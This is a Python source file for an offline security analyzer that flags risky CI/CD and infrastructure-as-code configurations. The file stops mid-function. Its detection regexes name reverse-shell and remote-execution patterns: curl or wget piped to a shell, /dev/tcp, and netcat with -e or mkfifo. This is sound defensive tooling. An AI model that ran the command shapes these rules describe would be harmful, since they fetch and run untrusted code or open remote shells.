"""iac_cicd_supplychain_analyzer.py -- Pure-stdlib IaC & CI/CD Supply-Chain Security Analyzer.

Deterministic, zero-weight static security analyzer for Infrastructure-as-Code and
CI/CD supply-chain artifacts (with optional `trivy config` bridge disabled by default):
  - GitHub Actions workflows (`github_actions`):
      * `cicd.gha.pull_request_target_injection` (`high`, MITRE `T1195.002`)
      * `cicd.gha.unpinned_third_party_action` (`medium`, MITRE `T1195.002`)
      * `cicd.gha.broad_write_all_permissions` (`high`, MITRE `T1098`)
      * `cicd.gha.remote_script_pipe_exec` (`high`, MITRE `T1059`)
  - GitLab CI pipelines (`gitlab_ci`):
      * `cicd.gitlab.script_injection` (`high`, MITRE `T1059`)
      * `cicd.gitlab.remote_include` (`high`, MITRE `T1195.002`)
      * `cicd.gitlab.privileged_runner_or_socket` (`high`, MITRE `T1611`)
      * `cicd.gitlab.remote_script_pipe_exec` (`high`, MITRE `T1059`)
  - Jenkins pipelines (`jenkins`):
      * `cicd.jenkins.script_injection` (`high`, MITRE `T1059`)
      * `cicd.jenkins.groovy_runtime_eval` (`high`, MITRE `T1059`)
      * `cicd.jenkins.privileged_container_or_socket` (`high`, MITRE `T1611`)
      * `cicd.jenkins.remote_script_pipe_exec` (`high`, MITRE `T1059`)
      * `cicd.jenkins.unpinned_agent_image` (`medium`, MITRE `T1195.002`)
  - Dockerfiles & Kubernetes/Helm manifests (`dockerfile`, `kubernetes`, `helm`):
      * `iac.container.privileged_or_host_escape` (`high`, MITRE `T1611`)
      * `iac.container.root_user_or_latest_tag` (`medium`, MITRE `T1610`)
      * `iac.container.remote_script_pipe_exec` (`high`, MITRE `T1059`)
      * `iac.k8s.cluster_admin_binding` (`high`, MITRE `T1098`)
      * `iac.helm.unpinned_chart_dependency` (`medium`, MITRE `T1195.002`)
  - Docker Compose (`docker_compose`):
      * `iac.compose.privileged_or_host_escape` (`high`, MITRE `T1611`)
      * `iac.compose.root_user_or_latest_tag` (`medium`, MITRE `T1610`)
      * `iac.compose.remote_script_pipe_exec` (`high`, MITRE `T1059`)
  - Terraform HCL/JSON (`terraform`):
      * `iac.tf.public_wildcard_ingress_or_iam` (`high`, MITRE `T1098`)
      * `iac.tf.unencrypted_storage_or_public_acl` (`medium`, MITRE `T1530`)
      * `iac.tf.remote_module_unpinned` (`high`, MITRE `T1195.002`)
      * `iac.tf.registry_module_unpinned` (`medium`, MITRE `T1195.002`)
      * `iac.tf.provisioner_exec` (`high`, MITRE `T1059`)

Zero hand-tuned weights, zero hardcoded TOOL_P90 floats, basename-only evidence (0 PII),
strictly offline by default (`use_trivy=False`, zero network I/O in `--self-check`).

Standalone CLI:
    python iac_cicd_supplychain_analyzer.py [<path>] [--use-trivy] [--compact] [--self-check]
"""
from __future__ import annotations

import argparse
import json
import os
import re
import shutil
import subprocess
import sys
import time
from collections.abc import Sequence
from pathlib import Path
from typing import Annotated, Any

import setup_tools
import tools_re
from models import FindingsDoc, dicts_to_findings, normalize_finding
from typed_graph import REG, Domain

__all__ = [
    "SCHEMA_VERSION",
    "TOOL_NAME",
    "analyze_iac_artifact",
    "analyze_iac_text",
    "audit_iac_cicd_manifest",
    "classify_iac_artifact",
    "discover_trivy_binary",
    "discover_zizmor_binary",
    "main",
    "parse_zizmor_json",
    "run_zizmor_json",
]

SCHEMA_VERSION = "rewb.iac_cicd_supplychain.v1"
TOOL_NAME = "iac_cicd_supplychain_analyzer"

_MAX_READ_BYTES = 2 * 1024 * 1024
_MAX_SCAN_CHARS = _MAX_READ_BYTES
_MAX_ITEMS = 8

_PIPE_EXEC_RE = re.compile(
    r"(?:\b(?:curl|wget)\b[^\n|]{0,240}\|\s*(?:sudo\s+)?(?:sh|bash|zsh|ash|dash|python3?|pwsh|powershell)\b|"
    r"/dev/tcp/\S+|"
    r"\bmkfifo\s+\S+[^\n]{0,160}\b(?:nc|netcat|ncat)\b|"
    r"/bin/(?:ba)?sh\s+-i\b[^\n]{0,120}\|\s*(?:nc|netcat|ncat)\b|"
    r"\b(?:nc|netcat|ncat)\b[^\n]{0,80}\s-e\s+\S+)",
    re.IGNORECASE,
)
_DOCKER_REMOTE_ADD_RE = re.compile(r"^\s*ADD\s+(?:--\S+\s+)*https?://\S+", re.MULTILINE | re.IGNORECASE)
_GHA_RUN_START_RE = re.compile(r"^([ \t]*)(?:-\s*)?run\s*:(.*)$")
_GHA_SHELL_INJ_EXPR_RE = re.compile(
    r"\$\{\{\s*(?:github\.event\.(?:issue|issue_comment|comment|discussion|discussion_comment|pull_request|"
    r"pull_request_target|pull_request_review|pull_request_review_comment|review|head_commit|commits|"
    r"workflow_run|pages|release)\b|github\.head_ref\b)"
)


def _has_gha_run_untrusted_expr(text: str) -> bool:
    """Linear O(N) YAML `run:` block scanner (zero ReDoS backtracking on large workflows)."""
    in_run = False
    run_indent = 0
    for line in text.splitlines():
        if in_run:
            stripped = line.lstrip(" \t")
            if not stripped:
                continue
            cur_indent = len(line) - len(stripped)
            if cur_indent > run_indent:
                if _GHA_SHELL_INJ_EXPR_RE.search(stripped):
                    return True
                continue
            in_run = False
        m = _GHA_RUN_START_RE.match(line)
        if m:
            tail = m.group(2).strip()
            if _GHA_SHELL_INJ_EXPR_RE.search(tail):
                return True
            in_run = True
            run_indent = len(m.group(1))
    return False
_GHA_USES_RE = re.compile(r"^\s*-?\s*uses\s*:\s*['\"]?([A-Za-z0-9_.-]+/[A-Za-z0-9_./-]+)@([^\s#'\"]+)", re.MULTILINE)
_GHA_USES_DOCKER_RE = re.compile(r"^\s*-?\s*uses\s*:\s*['\"]?docker://([^\s'\"]+)", re.MULTILINE)
_SHA40_RE = re.compile(r"^[0-9a-fA-F]{40}$")
_GHA_PRT_RE = re.compile(r"\bpull_request_target\b")
_GHA_UNTRUSTED_CTX_RE = re.compile(
    r"(?:github\.event\.(?:issue|issue_comment|comment|discussion|discussion_comment|pull_request|"
    r"pull_request_target|review|workflow_run|pages|release)\."
    r"(?:head\.(?:sha|ref|repo)|head_commit|title|body|head_branch|message)|"
    r"github\.head_ref\b)"
)
_GHA_WRITE_ALL_RE = re.compile(r"^\s*permissions\s*:\s*write-all\b", re.MULTILINE)
_GHA_ID_TOKEN_WRITE_RE = re.compile(r"^\s*id-token\s*:\s*write\b", re.MULTILINE)
_GHA_CONTENTS_WRITE_RE = re.compile(r"^\s*(?:contents|packages|security-events)\s*:\s*write\b", re.MULTILINE)

_DOCKER_FROM_RE = re.compile(r"^\s*FROM\s+(?:--platform=\S+\s+)?(\S+)", re.MULTILINE | re.IGNORECASE)
_DOCKER_USER_RE = re.compile(r"^\s*USER\s+(\S+)", re.MULTILINE | re.IGNORECASE)
_DOCKER_PRIV_RE = re.compile(r"(?:--privileged|/var/run/docker\.sock)", re.IGNORECASE)

_K8S_API_RE = re.compile(r"^\s*apiVersion\s*:\s*\S+", re.MULTILINE)
_K8S_KIND_RE = re.compile(
    r"^\s*kind\s*:\s*(?:Pod|Deployment|DaemonSet|StatefulSet|ReplicaSet|Job|CronJob|"
    r"ClusterRole|ClusterRoleBinding|Role|RoleBinding|Service|Ingress|ConfigMap|Secret)\b",
    re.MULTILINE,
)
_K8S_PRIV_RE = re.compile(
    r"(?:\bprivileged\s*:\s*true\b|\bhostPID\s*:\s*true\b|\bhostNetwork\s*:\s*true\b|"
    r"\bhostIPC\s*:\s*true\b|/var/run/docker\.sock|\bSYS_ADMIN\b|\ballowPrivilegeEscalation\s*:\s*true\b)",
    re.IGNORECASE,
)
_K8S_HOSTPATH_RE = re.compile(r"\bhostPath\s*:[\s\S]{0,160}?\bpath\s*:\s*['\"]?[^\s'\"}]+")
_K8S_CAPS_RE = re.compile(
    r"\bcapabilities\s*:[\s\S]{0,80}?\badd\s*:[\s\S]{0,80}?-\s*['\"]?(?:ALL|SYS_ADMIN|SYS_PTRACE|NET_ADMIN)\b",
    re.IGNORECASE,
)
_K8S_CLUSTER_ADMIN_RE = re.compile(r"\bcluster-admin\b", re.IGNORECASE)
_K8S_ROOT_USER_RE = re.compile(r"\brunAsUser\s*:\s*0\b")
_K8S_LATEST_IMAGE_RE = re.compile(r"^\s*-?\s*image\s*:\s*['\"]?([^\s'\"]+:latest)['\"]?", re.MULTILINE)

_TF_WILDCARD_CIDR_RE = re.compile(r"""(?:0\.0\.0\.0/0|::/0)""")
_TF_INGRESS_BLOCK_RE = re.compile(r"\bingress\s*\{")
_TF_JSON_INGRESS_RE = re.compile(r'"ingress"\s*:\s*([\[{])')
_TF_SG_RULE_RE = re.compile(r'\bresource\s+"aws_security_group_rule"\s+"[^"]*"\s*\{')
_TF_VPC_INGRESS_RULE_RE = re.compile(r'\bresource\s+"aws_vpc_security_group_ingress_rule"\s+"[^"]*"\s*\{')
_TF_AZURE_NSG_RE = re.compile(r'\bresource\s+"azurerm_network_security_rule"\s+"[^"]*"\s*\{')
_TF_GCP_FW_RE = re.compile(r'\bresource\s+"google_compute_firewall"\s+"[^"]*"\s*\{')
_TF_WILDCARD_IAM_ACTION_RE = re.compile(
    r"""(?:Action|actions)\\?["']?\s*[:=]\s*\[?\s*\\?["']\*\\?["']"""
)
_TF_WILDCARD_IAM_RES_RE = re.compile(
    r"""(?:Resource|resources)\\?["']?\s*[:=]\s*\[?\s*\\?["']\*\\?["']"""
)
_TF_PUBLIC_ACL_RE = re.compile(
    r"""(?:\bacl\s*=\s*["'](?:public-read(?:-write)?|authenticated-read)["']|"""
    r"""\b(?:block_public_acls|ignore_public_acls|block_public_policy|restrict_public_buckets)\s*=\s*false\b|"""
    r"""\b(?:allow_nested_items_to_be_public|allow_blob_public_access)\s*=\s*true\b|"""
    r"""\bcontainer_access_type\s*=\s*["'](?:blob|container)["']|"""
    r"""\b(?:member|members)\s*=\s*\[?\s*["']all(?:Authenticated)?Users["'])""",
    re.IGNORECASE,
)
_TF_UNENCRYPTED_RE = re.compile(
    r"""\b(?:encrypted|storage_encrypted|enable_https_traffic_only|https_traffic_only_enabled|kms_key_id_enabled)\s*=\s*false\b""",
    re.IGNORECASE,
)
_TF_S3_BUCKET_RE = re.compile(r'\bresource\s+"aws_s3_bucket"\s+"([^"]+)"\s*\{')
_TF_S3_SSE_RES_RE = re.compile(r'\bresource\s+"aws_s3_bucket_server_side_encryption_configuration"\s+"[^"]*"\s*\{')
_TF_S3_INLINE_SSE_RE = re.compile(
    r"\b(?:server_side_encryption_configuration\s*\{|encrypted\s*=\s*true\b)",
    re.IGNORECASE,
)
_TF_S3_POLICY_RES_RE = re.compile(r'\bresource\s+"aws_s3_bucket_policy"\s+"[^"]*"\s*\{')
_TF_POLICY_ALLOW_RE = re.compile(r"""["']Effect["']\s*:\s*["']Allow["']""", re.IGNORECASE)
_TF_POLICY_PUB_PRINCIPAL_RE = re.compile(
    r"""["']Principal["']\s*:\s*(?:["']\*["']|\{\s*["']AWS["']\s*:\s*\[?\s*["']\*["'])""",
    re.IGNORECASE,
)
_TF_POLICY_CONDITION_RE = re.compile(r"""["']Condition["']\s*:""", re.IGNORECASE)

_TF_MODULE_RE = re.compile(r'\bmodule\s+"([^"]+)"\s*\{')
_TF_SOURCE_RE = re.compile(r'\bsource\s*=\s*"([^"]+)"')
_TF_VERSION_RE = re.compile(r'\bversion\s*=\s*"([^"]+)"')
_TF_REMOTE_SOURCE_RE = re.compile(
    r"^(?:git::|hg::|http://|https://|ssh://|git@|github\.com/|bitbucket\.org/|gitlab\.com/|s3::|gcs::)",
    re.IGNORECASE,
)
_TF_LOCAL_SOURCE_RE = re.compile(r"^(?:\.{1,2}[/\\]|/)")
_TF_PINNED_REF_RE = re.compile(r"[?&]ref=[0-9a-fA-F]{40}(?:&|$)")
_TF_PROVISIONER_EXEC_RE = re.compile(r'\bprovisioner\s+"(?:local-exec|remote-exec)"', re.IGNORECASE)

_COMPOSE_SERVICES_RE = re.compile(r"^services\s*:\s*$", re.MULTILINE)
_COMPOSE_WORKLOAD_RE = re.compile(r"^\s+(?:image|build)\s*:", re.MULTILINE)
_COMPOSE_PRIV_RE = re.compile(
    r"(?:\bprivileged\s*:\s*true\b|"
    r"\bnetwork_mode\s*:\s*['\"]?host\b|"
    r"\bpid\s*:\s*['\"]?host\b|"
    r"\bipc\s*:\s*['\"]?host\b|"
    r"\buserns_mode\s*:\s*['\"]?host\b|"
    r"/var/run/docker\.sock|"
    r"\b(?:CAP_SYS_ADMIN|SYS_PTRACE|NET_ADMIN)\b|"
    r"\bseccomp\s*:\s*['\"]?unconfined\b|"
    r"\bapparmor\s*:\s*['\"]?unconfined\b|"
    r"\bcap_add\s*:\s*(?:\[\s*)?['\"]?(?:ALL|SYS_ADMIN)\b|"
    r"\bcap_add\s*:[\s\S]{0,40}?-\s*['\"]?(?:ALL|SYS_ADMIN)\b)",
    re.IGNORECASE,
)
_COMPOSE_IMAGE_RE = re.compile(r"^\s*image\s*:\s*['\"]?([^\s'\"#]+)", re.MULTILINE)
_COMPOSE_ROOT_USER_RE = re.compile(
    r"^\s*user\s*:\s*['\"]?(?:root|0(?::0)?)['\"]?\s*$", re.MULTILINE | re.IGNORECASE
)

_GITLAB_SCRIPT_START_RE = re.compile(r"^([ \t]*)(?:-\s*)?(?:before_script|script|after_script)\s*:(.*)$")
_GITLAB_UNTRUSTED_VAR_RE = re.compile(
    r"\$\{?\s*CI_(?:COMMIT_(?:MESSAGE|TITLE|DESCRIPTION|REF_NAME|BRANCH)|"
    r"MERGE_REQUEST_(?:TITLE|DESCRIPTION|SOURCE_BRANCH_NAME)|"
    r"EXTERNAL_PULL_REQUEST_SOURCE_BRANCH_NAME|TRIGGER_PAYLOAD|TRIGGER_SOURCE_BRANCH)\b"
)
_GITLAB_REMOTE_INCLUDE_RE = re.compile(
    r"(?:\bremote\s*:\s*['\"]?https?://|"
    r"\binclude\s*:\s*['\"]?https?://|"
    r"^\s*-\s*['\"]?https?://[^\s'\"]+)",
    re.MULTILINE | re.IGNORECASE,
)
_GITLAB_PROJECT_INCLUDE_RE = re.compile(r"\bproject\s*:\s*['\"]?[^\s'\"]+", re.IGNORECASE)
_GITLAB_REF_RE = re.compile(r"^\s*ref\s*:", re.MULTILINE)
_GITLAB_PRIV_RE = re.compile(
    r"(?:/var/run/docker\.sock|\bprivileged\s*[:=]\s*true\b|\bdocker:dind\b|--privileged\b)",
    re.IGNORECASE,
)

_JENKINS_PIPELINE_RE = re.compile(r"\bpipeline\s*\{")
_JENKINS_AGENT_RE = re.compile(r"\b(?:agent|stages)\b")
_JENKINS_NODE_STAGE_RE = re.compile(r"\bnode\s*\(")
_JENKINS_STAGE_RE = re.compile(r"\bstage\s*\(")
_JENKINS_SHELL_INJ_RE = re.compile(
    r"\b(?:sh|bat|powershell|pwsh)\b[\s\S]{0,240}?"
    r"(?:\$\{?\s*(?:params\b|env\b|CHANGE_[A-Za-z_]+|GIT_[A-Za-z_]+|BRANCH_[A-Za-z_]+|ghprb\w*|BUILD_[A-Za-z_]+)|"
    r"\$params\b|\$env\b)",
    re.IGNORECASE,
)
_JENKINS_GROOVY_EVAL_RE = re.compile(
    r"(?:@Grab\b|\bGroovyShell\b|\bevaluate\s*\(|\bEval\.(?:me|xy|x)\b|"
    r"\.execute\s*\(\s*\)|\bJenkins\.instance\b)"
)
_JENKINS_IMAGE_RE = re.compile(r"(?:\bimage\s*[:=]?\s*|\bdocker\.image\(\s*)['\"]([^'\"]+)['\"]")
_JENKINS_PRIV_RE = re.compile(
    r"(?:/var/run/docker\.sock|--privileged\b|\bprivileged\s*[:=]\s*true\b)",
    re.IGNORECASE,
)

_HELM_TEMPLATE_RE = re.compile(
    r"\{\{[- ]?\s*(?:\.Values\b|\.Release\b|\.Chart\b|\binclude\b|\btemplate\b|\btoYaml\b|\brequired\b)"
)
_HELM_CHART_DEP_NAME_RE = re.compile(r"^\s*-\s*name\s*:", re.MULTILINE)
_HELM_DEP_REPO_RE = re.compile(r"^\s*repository\s*:\s*['\"]?([^\s'\"]+)", re.MULTILINE)
_HELM_DEP_VERSION_RE = re.compile(r"^\s*version\s*:\s*['\"]?([^\s'\"]+)", re.MULTILINE)


def _strip_hash_comments(text: str, *, allow_slash_comments: bool = False) -> str:
    """Strip `#` comments (and optional `//`/`/* */` for HCL) outside quotes while preserving newlines."""
    out: list[str] = []
    i = 0
    n = len(text)
    in_quote: str | None = None
    at_line_start = True

    while i < n:
        ch = text[i]
        nxt = text[i + 1] if i + 1 < n else ""

        if in_quote is not None:
            out.append(ch)
            if ch == "\\" and i + 1 < n:
                out.append(nxt)
                i += 2
                continue
            if ch == in_quote:
                in_quote = None
            elif ch == "\n":
                in_quote = None
                at_line_start = True
            i += 1
            continue

        if allow_slash_comments and ch == "/" and nxt == "*":
            end = text.find("*/", i + 2)
            if end == -1:
                out.append("\n" * text[i:].count("\n"))
                break
            out.append("\n" * text[i : end + 2].count("\n") or " ")
            i = end + 2
            continue

        if (
            allow_slash_comments
            and ch == "/"
            and nxt == "/"
            and not (i > 0 and text[i - 1] in ":/")
        ) or (ch == "#" and (at_line_start or text[i - 1] in (" ", "\t"))):
            nl = text.find("\n", i)
            if nl == -1:
                break
            out.append("\n")
            i = nl + 1
            at_line_start = True
            continue

        if ch in ('"', "'"):
            in_quote = ch
            at_line_start = False
            out.append(ch)
            i += 1
            continue

        if ch == "\n":
            at_line_start = True
        elif ch not in (" ", "\t", "\r"):
            at_line_start = False

        out.append(ch)
        i += 1

    return "".join(out)


def _extract_balanced_block(text: str, open_idx: int, open_ch: str = "{", close_ch: str = "}") -> str:
    depth = 0
    in_quote: str | None = None
    n = len(text)
    i = open_idx
    while i < n:
        ch = text[i]
        if in_quote is not None:
            if ch == "\\" and i + 1 < n:
                i += 2
                continue
            if ch == in_quote:
                in_quote = None
            i += 1
            continue
        if ch in ('"', "'"):
            in_quote = ch
        elif ch == open_ch:
            depth += 1
        elif ch == close_ch:
            depth -= 1
            if depth == 0:
                return text[open_idx : i + 1]
        i += 1
    return text[open_idx:]


def _has_tf_public_ingress(text: str) -> bool:
    """Detect wildcard 0.0.0.0/0 or ::/0 strictly inside ingress rules (never egress)."""
    for m in _TF_INGRESS_BLOCK_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        if _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    for m in _TF_JSON_INGRESS_RE.finditer(text):
        och = m.group(1)
        cch = "]" if och == "[" else "}"
        blk = _extract_balanced_block(text, m.end() - 1, och, cch)
        if _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    for m in _TF_SG_RULE_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        if re.search(r'\btype\s*=\s*"ingress"', blk, re.IGNORECASE) and _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    for m in _TF_VPC_INGRESS_RULE_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        if _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    for m in _TF_AZURE_NSG_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        is_in = re.search(r'\bdirection\s*=\s*"inbound"', blk, re.IGNORECASE) is not None
        is_allow = re.search(r'\baccess\s*=\s*"allow"', blk, re.IGNORECASE) is not None
        if is_in and is_allow and (
            _TF_WILDCARD_CIDR_RE.search(blk)
            or re.search(r'\bsource_address_prefix\s*=\s*"\*"', blk, re.IGNORECASE) is not None
        ):
            return True
    for m in _TF_GCP_FW_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        is_egress = re.search(r'\bdirection\s*=\s*"egress"', blk, re.IGNORECASE) is not None
        if not is_egress and _TF_WILDCARD_CIDR_RE.search(blk):
            return True
    return False


def _find_tf_unencrypted_s3_buckets(text: str) -> list[str]:
    """Return `aws_s3_bucket` resource names lacking inline or companion SSE encryption."""
    sse_blocks = [
        _extract_balanced_block(text, m.end() - 1)
        for m in _TF_S3_SSE_RES_RE.finditer(text)
    ]
    unencrypted: list[str] = []
    for m in _TF_S3_BUCKET_RE.finditer(text):
        name = m.group(1)
        blk = _extract_balanced_block(text, m.end() - 1)
        if _TF_S3_INLINE_SSE_RE.search(blk):
            continue
        ref_pat = re.compile(rf"\baws_s3_bucket\.{re.escape(name)}\b")
        if any(ref_pat.search(sse_blk) for sse_blk in sse_blocks):
            continue
        unencrypted.append(name)
    return unencrypted


def _has_tf_public_s3_policy(text: str) -> bool:
    """Detect `aws_s3_bucket_policy` allowing wildcard Principal '*' without Condition."""
    for m in _TF_S3_POLICY_RES_RE.finditer(text):
        blk = _extract_balanced_block(text, m.end() - 1)
        if (
            _TF_POLICY_ALLOW_RE.search(blk)
            and _TF_POLICY_PUB_PRINCIPAL_RE.search(blk)
            and not _TF_POLICY_CONDITION_RE.search(blk)
        ):
            return True
    return False


def _image_ref_is_unpinned(img: str) -> bool:
    """Return True when a container image reference floats (no tag/digest or ':latest')."""
    low = img.strip().strip("'\"").lower()
    if not low or low == "scratch":
        return False
    if "@sha256:" in low:
        return False
    last_segment = low.rsplit("/", 1)[-1]
    if ":" in last_segment:
        return last_segment.endswith(":latest")
    return True


def _has_gitlab_script_untrusted_var(text: str) -> bool:
    """Linear scanner for untrusted GitLab CI variables interpolated inside script blocks."""
    in_script = False
    script_indent = 0
    for line in text.splitlines():
        if in_script:
            stripped = line.lstrip(" \t")
            if not stripped:
                continue
            cur_indent = len(line) - len(stripped)
            if cur_indent > script_indent or (
                cur_indent == script_indent and stripped.startswith("-")
            ):
                if _GITLAB_UNTRUSTED_VAR_RE.search(stripped):
                    return True
                continue
            in_script = False
        m = _GITLAB_SCRIPT_START_RE.match(line)
        if m:
            tail = m.group(2).strip()
            if _GITLAB_UNTRUSTED_VAR_RE.search(tail):
                return True
            in_script = True
            script_indent = len(m.group(1))
    return False


def _find_tf_unpinned_modules(text: str) -> tuple[list[str], list[str]]:
    """Return (remote_unpinned, registry_unpinned) Terraform module names, bounded."""
    remote_unpinned: list[str] = []
    registry_unpinned: list[str] = []
    seen = 0
    for m in _TF_MODULE_RE.finditer(text):
        seen += 1
        if seen > 64:
            break
        name = m.group(1)
        blk = _extract_balanced_block(text, m.end() - 1)
        src_m = _TF_SOURCE_RE.search(blk)
        if not src_m:
            continue
        src = src_m.group(1).strip()
        if _TF_LOCAL_SOURCE_RE.match(src):
            continue
        ver_m = _TF_VERSION_RE.search(blk)
        version = ver_m.group(1).strip() if ver_m else ""
        if _TF_REMOTE_SOURCE_RE.match(src):
            if not _TF_PINNED_REF_RE.search(src):
                remote_unpinned.append(name)
        elif not version or version in {"*", "latest"} or version.startswith(">="):
            registry_unpinned.append(name)
        if len(remote_unpinned) >= _MAX_ITEMS and len(registry_unpinned) >= _MAX_ITEMS:
            break
    return remote_unpinned[:_MAX_ITEMS], registry_unpinned[:_MAX_ITEMS]


def _find_helm_unpinned_deps(text: str) -> list[str]:
    """Return unpinned remote Helm chart dependencies from Chart.yaml text, bounded."""
    starts: list[int] = []
    for match in _HELM_CHART_DEP_NAME_RE.finditer(text):
        starts.append(match.start())
        if len(starts) >= _MAX_ITEMS * 4 + 1:
            break
    unpinned: list[str] = []
    for idx, start in enumerate(starts):
        if len(unpinned) >= _MAX_ITEMS:
            break
        if idx + 1 < len(starts):
            chunk = text[start : starts[idx + 1]]
        else:
            # last dependency block stops at the next non-indented key if present
            tail = text[start:]
            stop = re.search(r"\n[A-Za-z_][\w-]*\s*:", tail)
            chunk = tail[: stop.start()] if stop else tail
        name_m = re.search(r"-\s*name\s*:\s*['\"]?([^\s'\"]+)", chunk)
        repo_m = _HELM_DEP_REPO_RE.search(chunk)
        if not repo_m:
            continue
        repo = repo_m.group(1).strip()
        if repo.startswith(("file://", "./", "../")):
            continue
        if not re.match(r"^(?:https?://|git\+|git@|oci://|ssh://|github\.com/|gitlab\.com/)", repo, re.IGNORECASE):
            continue
        ver_m = _HELM_DEP_VERSION_RE.search(chunk)
        ver = ver_m.group(1).strip() if ver_m else ""
        if not ver or ver in {"*", "latest"} or ver.startswith(">="):
            dep_name = name_m.group(1) if name_m else "dependency"
            unpinned.append(f"{dep_name}@{repo}")
    return unpinned


def _safe_basename(path_or_name: str | Path) -> str:
    raw = str(path_or_name or "artifact")
    base = Path(raw.replace("\\", "/")).name
    return base or "artifact"


def discover_trivy_binary() -> str | None:
    """Locate optional `trivy` binary via env var, user local bin dir, or PATH."""
    env_override = os.environ.get("REWB_TRIVY_BIN", "").strip()
    if env_override and Path(env_override).is_file():
        return str(Path(env_override))
    local_app = os.environ.get("LOCALAPPDATA", "").strip()
    if local_app:
        for fname in ("trivy.exe", "trivy"):
            cand = Path(local_app) / "tool-graph" / "bin" / fname
            if cand.is_file():
                return str(cand)
    return shutil.which("trivy")


def discover_zizmor_binary() -> str | None:
    """Locate optional `zizmor` binary via `REWB_ZIZMOR_BIN` or `setup_tools.find_installed_binary`."""
    env_override = os.environ.get("REWB_ZIZMOR_BIN", "").strip()
    if env_override and Path(env_override).is_file():
        return str(Path(env_override))
    return setup_tools.find_installed_binary("zizmor")


def classify_iac_artifact(path: str | Path, *, content: str | None = None) -> str:
    """Classify an artifact path/content into an IaC/CI-CD family or `'not_iac'`."""
    raw_str = str(path or "").replace("\\", "/")
    low_path = raw_str.lower()
    p = Path(raw_str)
    name_low = p.name.lower()
    suffix_low = p.suffix.lower()

    if name_low == "dockerfile" or name_low.startswith("dockerfile.") or name_low.endswith(".dockerfile"):
        return "dockerfile"
    if suffix_low == ".tf" or name_low.endswith(".tf.json"):
        return "terraform"
    if name_low == "jenkinsfile" or name_low.startswith("jenkinsfile.") or name_low.endswith(".jenkinsfile"):
        return "jenkins"
    if name_low in (".gitlab-ci.yml", ".gitlab-ci.yaml"):
        return "gitlab_ci"
    if name_low in ("docker-compose.yml", "docker-compose.yaml", "compose.yml", "compose.yaml") or (
        name_low.startswith(("docker-compose.", "compose.")) and suffix_low in (".yml", ".yaml")
    ):
        return "docker_compose"
    if name_low == "chart.yaml":
        return "helm"

    if suffix_low in (".yml", ".yaml"):
        if ".github/workflows/" in low_path:
            return "github_actions"
        if name_low == "values.yaml" and (p.parent / "Chart.yaml").is_file():
            return "helm"
        text = content
        if text is None and p.is_file():
            try:
                text = p.read_bytes()[:65536].decode("utf-8", errors="ignore")
            except OSError:
                text = ""
        if text:
            is_k8s = bool(_K8S_API_RE.search(text) and _K8S_KIND_RE.search(text))
            is_helm_template = bool(_HELM_TEMPLATE_RE.search(text))
            in_templates_dir = "/templates/" in low_path
            if is_k8s:
                if is_helm_template or in_templates_dir:
                    return "helm"
                return "kubernetes"
            if is_helm_template and in_templates_dir:
                return "helm"
            if (
                re.search(r"^\s*['\"]?on['\"]?\s*:", text, re.MULTILINE)
                and re.search(r"^\s*jobs\s*:", text, re.MULTILINE)
                and "runs-on:" in text
            ):
                return "github_actions"
            has_gitlab_script = re.search(
                r"^\s*(?:script|before_script|after_script)\s*:", text, re.MULTILINE
            ) is not None
            has_gitlab_trigger = re.search(r"^\s*(?:stages|include)\s*:", text, re.MULTILINE) is not None
            if has_gitlab_script and has_gitlab_trigger:
                return "gitlab_ci"
            if _COMPOSE_SERVICES_RE.search(text) and _COMPOSE_WORKLOAD_RE.search(text):
                return "docker_compose"
            if _JENKINS_PIPELINE_RE.search(text) and _JENKINS_AGENT_RE.search(text):
                return "jenkins"
            if _JENKINS_NODE_STAGE_RE.search(text) and _JENKINS_STAGE_RE.search(text):
                return "jenkins"
    return "not_iac"


def _decide(findings: Sequence[dict[str, Any]]) -> str:
    verdict_findings = [f for f in findings if f.get("authority") != "enrichment"]
    highs = sum(1 for f in verdict_findings if f.get("severity") == "high")
    meds = sum(1 for f in verdict_findings if f.get("severity") == "medium")
    if highs >= 1:
        return "block"
    if meds >= 1:
        return "warn"
    return "allow"


def _analyze_gha(text: str, safe_name: str) -> list[dict[str, Any]]:
    findings: list[dict[str, Any]] = []
    has_prt_ctx = bool(_GHA_PRT_RE.search(text) and _GHA_UNTRUSTED_CTX_RE.search(text))
    has_run_expr_inj = _has_gha_run_untrusted_expr(text)
    if has_prt_ctx or has_run_expr_inj:
        findings.append({
            "rule": "cicd.gha.pull_request_target_injection",
            "severity": "high",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Workflow interpolates untrusted GitHub event context into pull_request_target or shell run block.",
            "evidence": {
                "trigger": "pull_request_target" if has_prt_ctx else "run_shell_expression_injection",
            },
        })

    unpinned: list[str] = []
    for match in _GHA_USES_RE.finditer(text):
        action_name, ref = match.group(1), match.group(2)
        if not _SHA40_RE.match(ref):
            unpinned.append(f"{action_name}@{ref}")
            if len(unpinned) >= _MAX_ITEMS:
                break
    if len(unpinned) < _MAX_ITEMS:
        for match in _GHA_USES_DOCKER_RE.finditer(text):
            docker_ref = match.group(1).strip()
            if "@sha256:" not in docker_ref.lower():
                unpinned.append(f"docker://{docker_ref}")
                if len(unpinned) >= _MAX_ITEMS:
                    break
    if unpinned:
        findings.append({
            "rule": "cicd.gha.unpinned_third_party_action",
            "severity": "medium",
            "mitre": ["T1195.002"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": f"Workflow references {len(unpinned)} unpinned third-party action(s) without 40-char commit SHA.",
            "evidence": {"unpinned_actions": unpinned},
        })

    if _GHA_WRITE_ALL_RE.search(text) or (
        _GHA_ID_TOKEN_WRITE_RE.search(text) and _GHA_CONTENTS_WRITE_RE.search(text)
    ):
        findings.append({
            "rule": "cicd.gha.broad_write_all_permissions",
            "severity": "high",
            "mitre": ["T1098"],
            "tool": TOOL_NAME,
            "artifact": safe_name,
            "message": "Workflow grants broad write-all or elevated id-token+contents write permissions.",
            "evidence": {"write_all": bool(_GHA_WRITE_ALL_RE.search(text))},
        })

    if _PIPE_EXEC_RE.search(text):
        findings.append({
            "rule": "cicd.gha.remote_script_pipe_exec",
